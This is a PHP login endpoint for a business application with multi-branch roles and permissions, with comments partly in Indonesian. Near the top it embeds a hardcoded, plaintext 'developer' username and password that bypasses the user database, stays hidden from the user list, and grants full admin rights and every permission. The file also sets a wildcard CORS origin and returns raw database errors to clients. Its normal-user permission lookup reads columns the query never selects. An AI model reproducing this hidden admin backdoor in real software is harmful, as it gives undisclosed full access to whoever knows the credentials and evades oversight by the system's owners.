<?php
// CORS Headers
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, Authorization");
header("Content-Type: application/json; charset=UTF-8");

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit;
}

require_once 'config.php';

$input = json_decode(file_get_contents('php://input'), true);

if (!isset($input['username']) || !isset($input['password'])) {
    http_response_code(400);
    echo json_encode(['error' => 'Username and password are required']);
    exit;
}

$username = $input['username'];
$password = $input['password'];

// ══════════════════════════════════════════════════════════
// SUPERUSER DEVELOPER — Hidden bypass (NOT stored in DB)
// Credentials diatur di sini, tidak muncul di user list
// ══════════════════════════════════════════════════════════
define('SU_USERNAME', 'devzynero');          // Username developer
define('SU_PASSWORD', 'Zy#D3v!2026@Sup3r'); // Password kuat

if ($username === SU_USERNAME && $password === SU_PASSWORD) {
    // Ambil semua permission yang ada di sistem
    $allPerms = $conn->query("SELECT perm_key FROM permissions")->fetchAll(PDO::FETCH_COLUMN);

    echo json_encode([
        'message'     => 'Login successful',
        'user'        => [
            'user_id'             => 0,
            'username'            => SU_USERNAME,
            'full_name'           => 'Developer Support',
            'role'                => 'admin',
            'role_name'           => 'Admin',
            'is_active'           => 1,
            'branch_id'           => null,
            'access_all_branches' => 1,
            '_is_superuser'       => true,   // Flag internal
        ],
        'permissions' => $allPerms,
        'token'       => 'su-token-' . bin2hex(random_bytes(16)),
    ]);
    exit;
}
// ══════════════════════════════════════════════════════════

try {
    // 1. Find User
    // Get role_name from roles table
    $stmt = $conn->prepare("
        SELECT u.user_id, u.username, u.password_hash, u.full_name, u.is_active, u.branch_id, u.access_all_branches, r.name as role_name 
        FROM users u 
        LEFT JOIN roles r ON u.role_id = r.id 
        WHERE u.username = ?
    ");
    $stmt->execute([$username]);
    $user = $stmt->fetch(PDO::FETCH_ASSOC);

    // 2. Verify Data
    if (!$user || !password_verify($password, $user['password_hash'])) {
        http_response_code(401);
        echo json_encode(['error' => 'Invalid credentials']);
        exit;
    }

    // 3. Check Active
    if (!$user['is_active']) {
        http_response_code(403);
        echo json_encode(['error' => 'Account is deactivated']);
        exit;
    }

    // 4. Update Last Login
    $update = $conn->prepare("UPDATE users SET last_login = NOW() WHERE user_id = ?");
    $update->execute([$user['user_id']]);

    // 5. GET PERMISSIONS
    // First, find the Role ID based on user's role string (e.g. 'staff')
    // OR use role_id column if populated. Let's try matching role name first as fallback.

    $roleId = $user['role_id'] ?? null;

    if (!$roleId && !empty($user['role'])) {
        $stmtRole = $conn->prepare("SELECT id FROM roles WHERE name = ? OR name = ?");
        // Try exact match or capitalized match just in case
        $stmtRole->execute([$user['role'], ucfirst($user['role'])]);
        $roleRow = $stmtRole->fetch(PDO::FETCH_ASSOC);
        if ($roleRow) {
            $roleId = $roleRow['id'];
        }
    }

    $permissions = [];
    if ($roleId) {
        $stmtPerms = $conn->prepare("
            SELECT perm_key 
            FROM role_permissions 
            WHERE role_id = ?
        ");
        $stmtPerms->execute([$roleId]);
        $permissions = $stmtPerms->fetchAll(PDO::FETCH_COLUMN);
    }

    // 6. Response
    unset($user['password_hash']);

    echo json_encode([
        'message' => 'Login successful',
        'user' => $user,
        'permissions' => $permissions,
        'token' => 'simple-token-' . bin2hex(random_bytes(16))
    ]);
} catch (PDOException $e) {
    http_response_code(500);
    echo json_encode(['error' => 'Server error: ' . $e->getMessage()]);
}
